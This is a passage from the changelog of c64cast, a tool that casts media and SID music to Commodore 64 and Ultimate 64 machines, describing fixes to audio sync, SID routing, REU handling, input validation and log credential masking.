- **A seek, resume or A/B loop wrap on the 4-bit DAC can no longer leave the
  audio clock behind the sound for the rest of the scene.** A splice that
  caught a block of audio as it entered the queue dropped its samples from the
  clock but kept them counted as waiting, so the picture lagged the sound by
  that block until the scene ended.

- **A seek, resume or A/B loop wrap on the 4-bit DAC no longer leaves the
  picture up to a chunk of audio (about 85 ms) ahead of the sound** until the
  next one.

- **A short chunk during the audio prebuffer could push a ring write past the
  end of the ring.** The worker's NEUTRAL tail pad was gated on the consuming
  phase, so a collect window that closed short while prebuffering was written
  at its raw length and took the ring write pointer off the chunk grid the ring
  size is an exact multiple of. Both wrap guards check the address only after
  the increment, so the next chunk to cross the boundary went out first and its
  tail landed outside the ring — never played, and over memory another scene
  uses. Reachable on the ordinary mic path, where the worker starts before the
  input stream opens. Every short chunk is padded now; the partial-underrun
  counter stays consumption-phase-only.

- **A SID tune already playing on an UltiSID core of the right model is left
  alone.** On a U64 with no real SID socketed, every tune that named a chip
  model re-routed the core onto the address it already had, replaced a chosen
  filter curve such as `8580 Hi` with `8580 Lo` for the length of the tune, and
  turned Auto Address Mirroring off. The core's curve now counts as a match.

- **A SID/display conflict could advise a change that did not clear it.** The
  overlap check reports the first conflicting region and looks at screen RAM
  before the bitmap, so a payload spanning both was reported as the screen
  conflict — and "load above $07E8" then lands straight in the hires bitmap.
  The remedy is worded off the highest region the display actually reserves.

- **A `.sid` file can no longer point c64cast's SID-silencing writes at
  arbitrary I/O chips.** A PSID v3/v4 header declares its extra SID chips as
  one byte each, decoded as `$D000 | byte << 4`. That arithmetic always lands
  inside `$D010-$DFF0`, so the range check meant to reject a malformed byte
  could never fire and *every* nonzero byte named a chip — including `$C0`,
  which put a "SID" on CIA #1, where the waveform scene's 25-byte teardown
  write stops the jiffy IRQ and the keyboard scan until the machine is
  physically reset. Extra-SID bytes are now validated against the windows the
  PSID spec actually permits (even bytes resolving to `$D420-$D7E0` or
  `$DE00-$DFE0`), and a byte outside them degrades to single-SID the way the
  code always claimed it did. Chip bases are also de-duplicated: two chips
  declared at the same — or overlapping — address used to let the later one
  silently take over the earlier one's register shadow, leaving that chip's
  scope window flat for the whole tune while the audience heard it play.

- **A SID file could paint a system-mismatch arrow that was not there.** The
  oscilloscope's metadata row marks a clock mismatch with a `\x01` sentinel,
  swapped for a mirrored right-arrow glyph wherever it appears in the row, and
  the PSID/RSID copyright field reached that row as raw bytes. The three header
  text fields are now decoded as ISO-8859-1 with control characters replaced by
  spaces.

- **A `.sid` header can no longer declare a SID chip on top of the REU.** The
  PSID spec permits an extra chip anywhere in `$DE00-$DFE0`, and `$DF00` is
  where c64cast drives its own REU: a 25-byte teardown write there lands on
  the command registers, two of which the audio ring's interrupt handler reads
  back mid-transfer as its destination pointer. Bases whose register window
  reaches the REU are refused and the tune degrades to single-SID.

- **A `.sid` tune on an Ultimate 64 with an ARMSID now plays on the ARMSID,
  switched to the model the tune asks for.** The chip's model is a setting, but
  SID autoconfig compared the socket's `ARMSID` label against `6581`/`8580`,
  never matched, and moved every tune to an UltiSID core with the socket
  disabled. The model is restored when the scene ends.

- **A SID whose INIT was cut short reported a complete RAM footprint.** The
  footprint places the relocated C64-side player in RAM the tune demonstrably
  never touches, and it carries a flag saying whether the sample can be
  trusted. That flag was computed from the wall clock and one instruction-set
  check, and never from the emulator's own "this routine did not finish" —
  so a tune whose INIT hit its 2 M-cycle cap (a fat decompressor) or its
  deadline handed the player a hole that the rest of INIT was about to fill.
  The result is the exact failure the footprint exists to prevent: silence and
  a crash to BASIC. Every way a run can end short now marks the sample.

- **A single bad sample from an audio input no longer silences the rest of
  the scene.** If a capture driver delivered one invalid (NaN or infinite)
  sample, or one so large it overflowed, the DSP stages held on to it and the 4-bit DAC output stayed stuck
  until the next scene. Invalid samples are now treated as silence (or full
  scale, for an infinite one) when they arrive.

- **A single scene that cannot start now ends the run with an error.** A
  one-scene show whose file was missing or unreadable, or whose tune would not
  load, set itself up again many times a second with `loop = true`, logging the
  same error each time, and with `loop = false` exited as if it had played. It
  now stops at once with one error that names the scene and the reason, and
  c64cast exits with status 1, looping or not.

- **A slideshow of full-size photos no longer spends most of each frame
  resizing.** Each picture was held at its decoded size, so the display mode
  shrank the same 12-megapixel still to C64 resolution on every frame, about
  50 ms a frame; a picture is now shrunk once when it is loaded.

- **A slideshow with one unreadable picture no longer ends early.** When the
  picture that failed to decode was the last one left in the shuffle, the
  slideshow ended as if no picture in the folder could be shown; it now
  reshuffles the pictures that do decode and plays on for its full
  `duration_s`.

- **A slow tune no longer pegs a core to keep the oscilloscope in step.** The
  poll thread catches the host emulator up to wall clock each wakeup, bounded
  by a tick count that assumed each tick costs 0.2 ms. A PLAY that stays
  legally inside the emulator's per-pass budget can cost 15.8 ms, making the
  same batch 1.9 seconds long on a thread whose period is a sixtieth of a
  second — and the tune sets the rate the batch is sized against. The batch
  now also stops after half a poll period, leaving the rest to the renderer,
  and says once that the scope is running behind the audio.

- **A slow U64 web server no longer makes `$D418` DAC audio replay itself.**
  The audio worker reads the C64's playback position over REST once per chunk,
  and a read slower than about 40 ms made it fall behind the player, which
  then replayed a lap-old ring. A slow read is now skipped, with a warning,
  and reading backs off until it is prompt again.

- A start worker that could not be spawned wedged the host permanently in
  `starting`: nothing else leaves that state, so `start`/`switch` refused
  forever and a stop only armed a flag. The failed spawn now rolls the
  generation back, lands in `error` (which is startable) and still raises.

- **A still picture now repaints after a dropped Ultimate DMA connection.**
  When the connection to an Ultimate was reset with writes still unconfirmed
  (the DMA service switched off, for instance), or a write failed outright on
  any device, the parts of the picture those writes
  carried stayed wrong until they next changed, because c64cast remembered
  them as sent. It now forgets everything it sent after such a loss, and the
  next frame redraws the whole picture. While the machine stays unreachable,
  c64cast now waits between reconnect attempts, from half a second up to
  8 seconds, instead of trying again on every write; against a switched-off
  Ultimate each attempt could stall the picture and the audio for up to
  5 seconds.

- **A stop pressed during a show switch was discarded, and the switch
  started the new show anyway.** `stop()` consulted only the supervisor's
  state, so for the whole duration of a `switch` an operator's stop was
  refused as "not running" during the teardown and dropped in the idle gap
  before the replacement was claimed — answered `202` by the route either
  way. A stop landing anywhere inside a switch now cancels the pending
  start.

- **A stream whose picture never comes no longer hangs the color pre-scan.**
  With `force_palette` or `hardware_palette = "source"`, a video scene scans
  the source's colors before playback. On a stream that keeps sending sound
  but no picture, that scan read forever and the scene never started. On a
  network input it now gives up after 30 seconds without a picture and plays
  without the pre-scan.

- **A video URL or stream no longer stalls setup under `[audio].use_reu_pump`.**
  The REU pump preloads a clip's whole soundtrack before it plays, and a live
  stream has no end: setup waited for as much sound as the REU holds (about
  half an hour at the DAC's rates) to arrive in real time, or for good when the
  stream's sound track sent nothing. A network input now streams its sound as
  it would with the pump off; local files still use the pump.

- **A throttled warning shows again the next time its condition recurs after a
  flood.** An ASID host or MIDI controller that set one off many times in a row
  left the count of its last second's repeats pending, and the next occurrence,
  however much later, went out at DEBUG and was hidden at the default log level.
  An occurrence after a quiet second now goes out at WARNING (ERROR for a
  traceback), carrying that count.

- **A transient link error during an ASID SID remap no longer ends the scene.**
  The remap's hardware half is now guarded and retried on the next frame, and
  the active chip count is published only once the scope has the windows to
  match it. Previously a raise between the two left the scene indexing past its
  own window list on every later frame, which the playlist treats as a crashed
  scene and retires permanently.

- **A tune's whole host-emulation analysis now shares one time budget, and a
  cut-short measurement says so.** Scene setup emulates a SID once per
  footprint and once per subtune — up to 18 runs — and each run drew its own
  wall-clock deadline, so a 306-byte file declaring 16 subtunes blocked the
  main thread for 43 seconds before the first note, and one SHIFT press
  re-spent it with the audio already silenced. The runs now share a single
  six-second budget, an INIT is bounded by the clock instead of only by an
  emulated-cycle count, and a run that gives up early is reported as an
  incomplete sample rather than returned as if it had finished. An incomplete
  sample no longer pins one display bank for every subtune, and it is called
  out in the log where the C64-side player's RAM slot is chosen from it.

- **Model autoconfig no longer silences a SID chip by moving its socket out from
  under it.** When the first chip of a tune claimed the other socket (or
  UltiSID core) because it carried the right model, a later chip that had been
  playing on that socket was still counted as served there — and was left
  addressed to nothing. The later chip now gets a place of its own.

- **A URL carrying a comma was cut into pieces.** The `file =` spec was split
  on every comma before anything looked at the scheme, so the standard Akamai
  HLS shape (`.../clip_,500,800,.mp4.csmil/master.m3u8`) became a truncated URL
  plus fragments reported as paths with the wrong extension — naming things the
  user never typed. yt-dlp's own resolved stream URLs, which a URL video scene
  writes back into its file spec, routinely carry commas in query parameters.
  After a URL entry a comma now separates only when the next fragment announces
  a new entry (it begins with whitespace, or is itself a URL), so
  `http://h/a.mp4, b.mp4` is still two entries and `http://h/a.mp4,b.mp4` is
  one URL.

- **A username and password in a media URL no longer reach `--log-file`,
  the web console's log, or its config-check report.** When a private
  `https://user:token@…` audio or video file failed to open, the error
  quoted the whole URL, and only `token=`/`sig=`-style values were masked.
  The `user:token@` part is masked now as well, and so is the `hmac=`
  signature in an Akamai `__token__=` or `hdnts=` parameter, URL-encoded
  (`hmac%3D…`, `%26sig%3D…`) or not. So are `pwd=`, `passwd=`,
  `passphrase=`, `passcode=`, `loginpas=`, `pass=`, `auth=`, `jwt=` and
  `credential(s)=` values, in a query string, a `key=value` or `key: value`
  pair, or JSON: an IP camera's `videostream.cgi?user=admin&pwd=…` or
  `?loginuse=admin&loginpas=…` URL kept its password before. A key that
  runs on past one of those names, such as `author=` or `pass_count=`, keeps
  its value, and so does one with `pass` or `auth` glued onto its end, such
  as `bypass=` or `oauth=`. The terminal
  still shows the URL as it was.

- **A video clip shorter than about half a second now plays its sound and
  ends with the clip.** The audio waits for half a second of sound before it
  starts, so on the DAC such a clip never started at all and the scene did not
  end when the clip did, and the sampler waited out a 2 s timeout before
  playing it.

- **A video or audio-file scene on the Ultimate Audio sampler plays sound
  every time it comes round, not just the first time.** A scene keeps its
  sampler between plays, and stopping it latched the sampler shut. So when a
  playlist looped, or `--loop` repeated a single clip, every later play
  waited two seconds for audio that never came and then played silence.
  Audio-file scenes also stopped reacting to the music. The scene now resets
  the sampler before it starts feeding it.

- **A video scene with sampler audio spent a second in teardown.** Closing the
  video source bounded-joins the demux thread that feeds the sink, and on the
  sampler that thread parks in `push_samples` until the sampler stops — which
  is what the audio stop does, and it ran behind the close. The close burned
  its full 1 s bound and logged a join timeout; the audio now stops in front
  of it.

- **A video seek, jog, loop wrap or resume now lands on the frame at its
  target, with the sound from that moment.** It used to land on the
  keyframe before the target, up to one keyframe interval early, and show
  that picture labeled as the target; the sound started a little before the
  picture. A loop slot saved from a position read right after such a seek
  recalls the position it says, which can be a little later than the
  picture it was saved over. `start_s` (and a URL timestamp) now start on
  the exact moment the same way, and a file whose streams start after 0
  seeks to the right place.

- **A video streamed from a URL no longer hangs the show when the server stops
  answering a seek.** Starting at `start_s`, the loudness scan, the color
  pre-scan and a seek from the transport controls all waited forever on a
  silent server; each now gives up after the 30 s read timeout. A failed start
  seek fails the scene, the loudness scan plays at unity gain, the color
  pre-scan is skipped, and a failed transport seek ends the scene.

- **A video whose audio fell behind on the Ultimate Audio sampler stays in
  sync with its sound.** When the decoder could not keep up, the sampler moved
  the audio later to keep it playing, but the picture kept following the
  sampler's own clock, so it ran ahead of the sound by the same amount for the
  rest of the scene. The picture now follows the audio as heard, through to
  the end of the track.

- **A video whose sound ends a few seconds before its picture now plays the
  picture to its end on the 4-bit DAC.** The picture follows the sound, so it
  froze on the frame where the sound ran out and the scene never ended.

- **A video whose soundtrack ends before its picture now plays to the end and
  moves on.** The picture follows the sound played, so once the sound ran out
  the last pictures were never shown and the scene held its frame forever
  instead of ending. The sound is now padded with silence to the last
  picture, on both the streamed and the REU-staged audio paths.

- **A video whose sound starts late, stops for a while, or ends long before
  its picture now plays in sync to its end.** The sound played as soon as it
  was read, up to several seconds ahead of its picture, and a silent stretch
  longer than a few seconds froze the picture for good.

- **A video whose soundtrack fails to decode for the REU pump no longer ends the
  show.** The whole-track decode the REU audio pump needs raised straight out
  of the scene setup, and the playlist stopped; the clip now plays silent with
  an error in the log, as it already did when the pump failed to install.

- **A voice resting at frequency 0 draws the resting line, not a flat line
  pinned near the top of its strip.** With the waveform bits still selected and
  the envelope still open, a zero frequency froze the phase accumulator and
  every sample took the same value. The scope's own time-base picker already
  counted that case as silent; both now ask one predicate on the voice.

- **A `webcam` scene accepted `display = "blank"` and painted nothing.** Every
  other frame-bearing scene type refuses it with guidance, because blank mode
  ignores the frame it is handed; webcam was the one type with no validator, so
  the run opened the camera, grabbed frames and showed an empty screen with no
  error anywhere. `display = "random"` on a webcam now gets the same "only
  slideshow does" message its siblings give instead of a raw "unknown display
  mode".

- **A writer thread that outlived its shutdown can no longer arm the player
  behind teardown's back.** The join that stops it is deliberately bounded, and
  the arm sequence blocks in DMA before it swaps `$0314`, so an abandoned writer
  could finish afterwards and hook the vector to `$C000` with the SID already
  silenced and the next scene running — an orphaned handler rewriting the whole
  REU control block at up to 960 Hz, into the register pair the next scene's
  audio pump reads back as its write head. The arm and the disarm are now
  mutually exclusive, and the arm refuses outright once shutdown has begun.

- **A YouTube link shared from a playlist plays that video.** A `watch?v=…&list=…`
  link, the form YouTube's share button gives for a video opened from a
  playlist, was resolved as the playlist, so the scene played the playlist's
  first video instead of the one linked. The video in the link now wins.

- Adding a verb to the console's transport verb list without adding a dispatch
  branch would have silently saved or cleared one of the performer's persisted
  loop presets: the branch chain ended in an unconditional `loop_slot` enqueue
  with no `if`. The last branch is explicit and an unhandled verb is refused,
  with a test that walks the list and asserts each verb has its own effect.

- **After a network stall, `$D418` DAC audio picks up where it should instead
  of overwriting itself.** If the link to the C64 stalled for more than about
  a third of a second, the audio worker came back far behind its schedule and
  wrote as fast as the link allowed to catch up. That overran the audio it had
  just written before the C64 could play it, garbling up to as long as the
  stall itself, and squeezed the video's writes. The worker now restarts a
  safe distance ahead of the C64's playback and logs a warning. Live mic input
  that piled up during the stall is dropped rather than played late, and a
  warning says how many seconds of it went, whether or not the worker had to
  restart.

- **After a seek, one badly stamped audio packet no longer slows the
  recovery from a gap in the sound for the rest of the file.** A packet
  stamped far behind its picture widened the margin the silence fill keeps
  for as long as the file played; a seek now starts that measurement over.

- An abandoned switch was invisible to the console. When the previous session
  would not come down inside the timeout, the supervisor logged to the host's
  stderr and returned — no `last_error`, no transition — so a browser holding
  the `202` and the generation it had been promised saw nothing change at
  all, with `last_error: null`. Every way a switch can be abandoned now
  parks the reason in `last_error` and re-notifies the feed, and a teardown
  that *raised* does the same instead of settling as a clean `idle`.

- An all-generative playlist with `audio_source = "sid"` never got the
  ensemble audio-contention warning. `_scene_contends_for_audio` claims to
  mirror `Scene.competes_for_audio_lock()` and omitted `generative`, whose
  SID arm builds a source with `wants_audio_lock = True` — so the exact
  footgun that warning exists for shipped silently: the system idled whenever
  another held the slot and the user was told nothing. The mirror is pinned by
  a test now.

- **An ARM2SID's second SID now plays two-SID tunes and ASID streams on an
  Ultimate 64.** The firmware reports the chip as an ARMSID and socket 2 as
  empty, so the right channel was never used. c64cast now asks the chip itself,
  routes the tune's `$D420` chip to the right channel by setting `Ext DualSID
  Range Split` to `A5` for the scene, and sets each channel's model separately.
  The resolved-audio line names it as `socket2 (ARM2SID R 8580)`.

- **An ASID `0x30` write order can no longer invert a voice's hard restart.**
  A hard restart is two writes to one control register — gate off, then the
  re-attack — and the buffered player ordered a frame's writes by ASID register
  id. A recipe that named the second control id (25-27, the ordinary ones) but
  not the first emitted the re-attack at the recipe's position and the gate-off
  value after it, so the voice ended the frame gated off and never sounded. The
  order within a register is now the serializer's own property: the pair is
  positioned as a unit, whatever ids a recipe names or omits, and each write
  still takes the wait its own id was given.

- **An ASID host could buy an unbounded amount of log work with one 62-byte
  message.** The MIDI reader's drain is bounded at 64 messages a pass so the
  coalesced register flush and the stop check that ends teardown always run —
  but that bounds *messages*, and the wire picks the *work* per message. One
  WARNING costs ~322 us through the default terminal handler, so 64 of them in
  a pass is 20.6 ms on a loop that is otherwise sub-millisecond, and two
  warnings on the ASID path fired once per message with no gate at all: the
  over-long `0x30` timing recipe (18 MB/s into an unrotated `--log-file` at full
  decode rate) and the ring player's slot-truncation report, which runs at the
  ASID frame rate, 60 to 960 Hz, and can hold for a whole scene rather than a
  frame. Both now report at most once a second per stream — first occurrence at
  WARNING as written, a repeat at DEBUG carrying how many occurrences it stands
  for. One shared implementation rather than a hand-rolled flag apiece, and one
  instance per stream, owned by the scene that reads the port — so two systems
  in an ensemble each keep their own first report instead of whichever one is
  flooded first spending the other's. A drain pass now also releases after a
  quarter of the flush period however cheap the count bound thinks it has
  been. Nothing is dropped that used to be delivered:
  the pass checks its deadline before taking a message off the port, and the
  first message of a pass is never gated. That quarter-period budget is sized
  for the ASID reader, whose per-message cost is microseconds; the MIDI
  instrument scene, which writes to the SID over the link *inside* its drain,
  sizes its own from what a chord of notes costs on the link in use, so a note
  flood still retires a chord a pass rather than one message.

- **An ASID stream that grows to more SID chips no longer loses your mixer
  levels and pans at the end of the scene.** Each remap re-applies panning and
  volume, and the value it recorded as "original" was the one the previous pass
  had just written — so a core muted at setup and raised by the remap was put
  back OFF at teardown instead of at your own level.

- **An ASID stream can no longer keep the C64's IRQ rate after its scene ends.**
  The buffered ring player programs CIA #1 Timer A the moment it installs but
  hooks `$0314` only once a real-frame prebuffer arrives — and teardown restored
  the kernal latch only when it had reached that second step. A stream that sent
  one `0x31` speed message and no register frames at all therefore left Timer A
  at whatever rate it asked for: at the band ceiling that is a jiffy clock 16x
  fast and a third of the machine's cycles spent in `$EA31`, for every scene
  after it, until a power cycle. Teardown now restores the vector and the latch
  whenever the player touched the machine at all, and the scene repeats the
  restore itself rather than trusting the player's bookkeeping.

- **An ASID stream that merely mentions a high SID index no longer triggers a
  full 8-SID reconfiguration.** ASID can name up to chip 17, and a chip past
  `asid_max_sids` is downmixed onto the primary SID as documented — but the
  *growth* request was taken from the raw wire index instead, so a single
  message naming chip 11 mapped eight addresses, split the scope into eight
  windows (seven of which could never show anything), panned eight mixer
  sources and re-initialized the ring player.

- **An audio-file scene ends when its audio does.** The scene used to last
  as long as the file's header said, so a truncated download, a file that
  stopped decoding, or a header claiming a wrong length played silence for
  the difference. One test file claimed almost five years. With a folder or
  glob of tracks, the scene also used to take the length of the first track
  picked rather than the one playing. An explicit `duration_s` or `-t` still
  cuts the scene short.

- **An audio-file scene's teardown paused for its whole join timeout, then
  dropped the decoder it had failed to join.** A decode thread parked in
  `push_samples` on a full sampler queue is released by the audio stop, which
  ran *behind* the join — so the join spent its full 2 s and returned with the
  thread still running, and the reference was cleared anyway. Teardown now stops
  the sink ahead of the join, and a decoder that still survives it stays
  referenced: the next `setup()` on that source refuses to clear its stop signal
  or start a second decoder until the survivor exits.

- **An audio file shorter than about half a second plays.** On the 4-bit
  `$D418` DAC it was never heard, and its scene sat silent for five seconds
  past its length; on the Ultimate Audio sampler it started two seconds late.

- **An audio-file scene on a stream whose sound track sends nothing now
  stops.** The decoder only looked for the stop between packets of sound, so
  on a network stream carrying a picture but no sound it never saw one: the
  scene's teardown gave up waiting, and the decoder kept reading the stream in
  the background for as long as the server sent it.

- **An `[audio_features].fft_size` above 32768 is refused when the config
  loads.** Any size passed, and a mistyped one such as `17179869184` made the
  first reactive scene try to allocate hundreds of gigabytes.

- **An ensemble reload keeps the settings a system inherits from the master.**
  A reload (SIGHUP, `POST /reload`, or the console's reload button) rebuilt each
  system from its own file and the command line only, so anything it took from
  the master alone — `[playlist]`, `[interstitial]`, `[color]` and the rest of
  the cascade — went back to its default. A reload now composes each system
  exactly as startup does. On a TeensyROM, an explicit
  `[video].use_reu_staged = true` also stays off after a reload, as it is at
  startup, rather than reaching an REU the backend does not have.

- **An ensemble whose second system fails to start no longer leaves the first
  one held.** When a later system's setup failed with anything but c64cast's
  own startup errors (an unexpected network error, say, or Ctrl+C during
  startup), the systems already started kept their connection open and their
  REU, sampler, master volume, video output and palette changes in place.

- **An expired stream URL now says so.** A page URL (YouTube and friends) is
  resolved to a signed stream URL once, when the playlist is built, and the
  playlist replays that same URL on every loop — so a show running longer than
  the signature's lifetime starts failing with a bare `HTTPForbiddenError` that
  explains nothing. A remote 4xx now names the likely cause and the remedy:
  reload the playlist (SIGHUP, or `POST /reload`) to re-resolve it — advice
  limited to the 401/403 a stale signature actually answers with, since a 404
  is a pulled video and points somewhere else entirely. The URL itself is not
  quoted back, since it can carry a signature or credential: PyAV appends the
  filename to the exception's own string form, so the message is built from
  `strerror` rather than from the exception.

- An exported-but-empty `C64CAST_CONTROL_TOKEN` /
  `C64CAST_CONTROL_VIEWER_TOKEN` / `C64CAST_DMA_PASSWORD` blanked a
  configured value. `VAR=$UNSET_OTHER` in a service unit or `docker -e VAR`
  exports a string, not nothing, so the fold overwrote the token the config
  had legitimately set. Empty now counts as unset; to run with no token,
  leave the field empty and the variable unset.

- **An LED feedback channel above 15 no longer leaves every pad dark.** A
  controller profile's `feedback.channel` accepted any value up to 127, and
  every LED message on a channel above 15 failed silently, so no pad ever lit.
  A channel outside 0-15 now falls back to the default channel 0, and
  `--midi-setup` says so when one is typed instead of saving it.

- **An `osd.position` pad's double-tap hide now lasts past the current scene.**
  It wrote the per-scene static gate, which nothing re-stamps, so a pad hit to
  clear the audience screen quietly un-hid itself on the next auto-advance —
  and since the web console's PERF button hides the same OSD and *does*
  persist, the two controls hid one thing to two different depths. The pad now
  turns performance mode on and off, so it reaches as far as PERF does and a
  tap still brings the OSD back whichever gate is holding it down, including
  the config's own `[midi_control].osd = "off"`.

- **An overlay that fails mid-scene is still torn down, and comes back on the
  next lap.** When an overlay's setup or drawing raised, it was switched off
  for the scene and its teardown was skipped: the big-text overlay left its
  raster IRQ hooked and the keyboard masked into the next scene, and the
  RSS, weather, network and OBS status overlays left their poll threads
  running. It also stayed off for the rest of a looping playlist. Each
  overlay is now torn down whether or not it was switched off, and switched
  back on at its scene's next setup.

- **The web console refuses an overlong config ref or one favorite too many
  with a 4xx, not a server error.** Starring a 101st favorite, or a ref over
  512 bytes, answered 500. A start or switch naming a ref that long started the
  show and then answered 500; it is now refused with a 400 before anything
  starts, and the same command over the console's WebSocket is refused too. A
  ref that is not valid UTF-8 is refused with a 400 the same way.

- **An oversized `0x30` timing recipe no longer amplifies every later frame or
  silently deletes a SID chip.** The recipe is a SID write order, so it can be
  no longer than the register table and can name each register once — but
  neither bound was enforced, and the recipe persists until the next `0x30`. A
  400 KB SysEx message decoded to 200,000 entries and turned an ordinary
  four-register frame into 200,004 write ops, per frame, on the MIDI reader
  thread. The ops past what a slot holds were then dropped in silence, and
  because a multi-SID slot packs the chips in order, the ones that vanished
  belonged to the later chips: a two-chip tune lost its second chip's frame
  entirely with nothing logged. The decoder now caps the recipe and keeps a
  repeated register at its first position, and a slot that has to truncate says
  so.

- **An REU audio pump no longer starts on writes that never reached the C64.**
  On petscii and blank REU video scenes, and for the tail of every REU pump
  setup, a write lost on the network (a dropped or redialed DMA connection)
  went unnoticed, and the C64's interrupt was pointed at the pump anyway. It
  could then run leftover code or copy audio into color RAM. Each of those
  writes is now confirmed and retried; if one still does not land, the scene
  logs an error and plays without audio.

- **An REU video scene no longer plays part of the previous scene's soundtrack
  after a network blip during setup.** The track upload, its silent tail and
  the REU mic ring's silent prefill are now confirmed slice by slice and
  resent when lost. Before, a slice dropped by a broken DMA connection left
  the previous track's audio (or loud noise) in its place, with only a log
  warning. If a slice still does not land, the scene plays without audio.

- **An Ultimate 64 SID map can no longer put an emulated core on top of a real
  chip.** Planning for a `.sid` file's own chip addresses claimed a physical
  socket first and then placed the UltiSID cores without knowing where that
  socket sat. Because the firmware aligns a split core's base *downward*, a
  four-chip tune whose first address matched the socketed chip's model enabled
  the socket at `$D400` and put a half-split core over `$D400` too — the tune
  playing on the real chip and the emulation at once, audible as a detuned
  double, which is the one state this planner exists to prevent. Core placement
  now refuses a window that covers a claimed socket, and gives the socket up
  rather than the map when no split level clears it. Core bases are also bounded
  above, against the firmware's own address enum, instead of only below.

- **An Ultimate's network dropping out for a few seconds no longer ends the
  scene.** A REU-staged video (`hires`, `mhires`, or a REU-staged character
  mode) whose link stayed down past one reconnect attempt stopped with
  `scene '…' raised; advancing`, and with `loop = false` the show ended. Now
  the frames are skipped, the log says the link is down (and again every
  10 s while it stays down), and the picture comes back when the link does.
  The sampler's audio goes quiet during the outage, rather than looping the
  ring's last lap of audio (about 12 s at 44.1 kHz), and comes back with
  the link.

- **An Ultimate with a network password now accepts c64cast's REST calls as
  well as its DMA writes.** The firmware checks the same password on its REST
  API, in an `X-Password` header, and c64cast only ever sent it on the DMA
  socket. So with a password set the screen painted, but every REST call was
  refused with 403: machine reset, program and SID player launch, keyboard
  reads, and every config read and write (REU and sampler provisioning, SID
  routing, `--doctor`'s checks). `C64CAST_DMA_PASSWORD` and
  `[ultimate64].dma_password` now reach both links, so nothing in your setup
  changes. Startup and `--doctor` also now say so when the REST API refuses
  the password, instead of failing piecemeal later, and a password containing
  a control character or a leading or trailing space or tab, which an HTTP
  header cannot carry, is refused at startup (and by `--doctor --skip-probe`)
  without being echoed. `--dump-char-rom` and `--calibrate-dac` now exit 4
  with that message, or a refused DMA password or TeensyROM link error,
  instead of a traceback.

- **A config written from a source checkout points its `#:schema` line at
  `main`.** Without package metadata the version reads `0+unknown`, which was
  written into the URL as a release tag that does not exist, so editors could
  not fetch the schema.

- **An update check no longer offers a release your Python cannot install.**
  When a release needs a newer Python than the install runs on,
  `--check-for-updates`, `--doctor`, the web console's banner and
  `--motd-line` now name the Python it needs and the command that reinstalls
  c64cast on it, instead of pointing at `--upgrade`, which on that Python
  finds nothing to upgrade. (#702)

- **`[audio].dac_curve = "auto"` no longer applies the built-in UltiSID table
  to a real SID chip it couldn't identify.** On an Ultimate II+, and on an
  Ultimate 64 whose SID socket settings couldn't be read, `auto` assumed the
  emulated UltiSID was playing and picked its table. On a real 6581/8580 that
  table plays as heavy distortion. `auto` now uses the 4-bit linear DAC and
  warns, unless a `--calibrate-dac` calibration applies.

- **`[audio].dac_curve = "calibrated"` with no calibration now fails before
  touching the machine.** It could first switch the Ultimate's video output
  (making a capture device re-lock), reset the C64 and change its REU and audio
  settings, then put them all back and exit.

- **`[audio].dac_curve = "calibrated"` with no calibration on disk now exits
  with an error instead of a traceback, and no longer fails a run with
  `--no-audio`.** The curve was resolved even with audio off, and in an
  ensemble the missing table skipped the teardown of the systems already
  started, leaving their machines as the run had set them up.

- **`[audio].dither` drew from a process-wide random sequence, so a dithered
  capture could not be reproduced.** The realtime encoder fell back to numpy's
  global RNG, which every other numpy caller in the process shares and no run
  records — two takes of the same source produced different dither, and an A/B
  against `scripts/diags/quant_noise_ab.py` had nothing to hold fixed. Each
  `AudioStreamer` now owns one generator, seeded from system entropy and
  logged once at INFO (`audio: TPDF dither seed=N`) whenever dither is on, so
  a capture can be re-encoded from the seed its run wrote down. The dither
  itself is unchanged: same TPDF shape, same ±1 LSB, same exact-zero skip.

- **`[audio].sampler_clock_hz` outside 5000000..7500000 is refused when the
  config loads.** A slip such as `6160` or `61600000` used to be accepted
  and played sampler audio at the wrong speed, and `0` broke the sampler
  outright.

- **Audio shutdown skipped the rest of a cleanup block after one step failed.**
  Three stretches of teardown each sat under a single swallow, so one transient
  link error cost every write behind it in its own block: the KERNAL NMI vector
  — left pointing into RAM that the next scene is free to overwrite — together
  with SID volume and the DAC bias; or CIA #1's timer latch, leaving the jiffy
  clock, keyboard scan and cursor blink at the REU pump's kHz rate; or a
  microphone `close()` after a raising `stop()`. Each write is now guarded on
  its own and reports its own failure. The SID mute also moved behind the
  NMI-vector restore, which is what keeps a still-live NMI source from
  overwriting it.

- **In an ensemble, a system waiting for the audio slot can no longer be
  starved by another system.** A system whose playlist was all
  audio-bearing scenes released the slot and took it back within
  microseconds, so a system waiting for it (a single looping scene, a
  jump, a setup that had waited out a link outage) could wait for ever.
  The slot now goes to whichever system has waited longest. A scene's
  "UP NEXT" card that waited out an outage no longer waits for the slot
  on the next scene's behalf; the playlist resolves that scene again when
  the card ends.

- **A tempo tap with `tempo_source = "audio"` no longer throws the beat grid
  billions of beats forward.** The audio drive stamped the grid with wall-clock
  time while taps and MIDI bytes use the monotonic clock, so the first frame
  after a tap measured the gap between the two clocks as elapsed time. Launch
  quantization, the console's beat readout and `mod_source = "clock"` effects
  now stay on the beat across a tap.

- **`[audio_features].bands` of 10 or more no longer leaves the lowest band
  dead.** At the default 1024-sample window the lowest band read zero
  forever, which weakened the bass that drives brightness. Every band now
  covers at least one frequency bin, and a band count larger than the window
  can split is refused with an error instead of producing empty bands.

- **Auto-interleaved videos got almost none of a video scene's wiring.**
  `[playlist].interleave_videos` constructed its `VideoScene` directly and
  hand-copied one of the six things the video builder does — the frame-push
  cap. Everything else was silently absent, kept from crashing by the scene
  defaults: no `tempo_scale`, so the bitmap+`$D418`-DAC tempo compensation was
  switched off for exactly the hires_edges-over-DAC case it exists to correct
  and every interleaved clip played the documented ~11-12% slow while
  configured video scenes did not; no sampler resolution, so a sampler-capable
  Ultimate 64 played interleaved clips on the lo-fi 4-bit DAC (and took its
  20 fps cap) while every configured video scene in the same run got the
  off-bus sampler at full rate; and no `[color]` section, no
  `[midi_control].loop_audio`, no effect chain, no overlays, and none of the
  epilogue stamps — so `[midi_control].osd = "off"`, `[dsp].pre_emphasis` and
  `[debug].frame_numbers` were ignored on these scenes alone. They are built
  through `build_scene` on a synthetic video scene now, so there is nothing
  left to keep in sync by hand.

- **A multi-system start with a bad DAC curve on a later system no longer
  provisions the earlier ones first.** With `[audio].dac_curve = "calibrated"`
  and no calibration for the last system, the earlier systems had already
  switched the HDMI mode, set the REU, sampler and master volume, and reset
  the machine before the run stopped. Every system is now opened and its
  curve resolved before any is provisioned.

- **Double-buffered `hires` and `mhires` video no longer shows the next frame
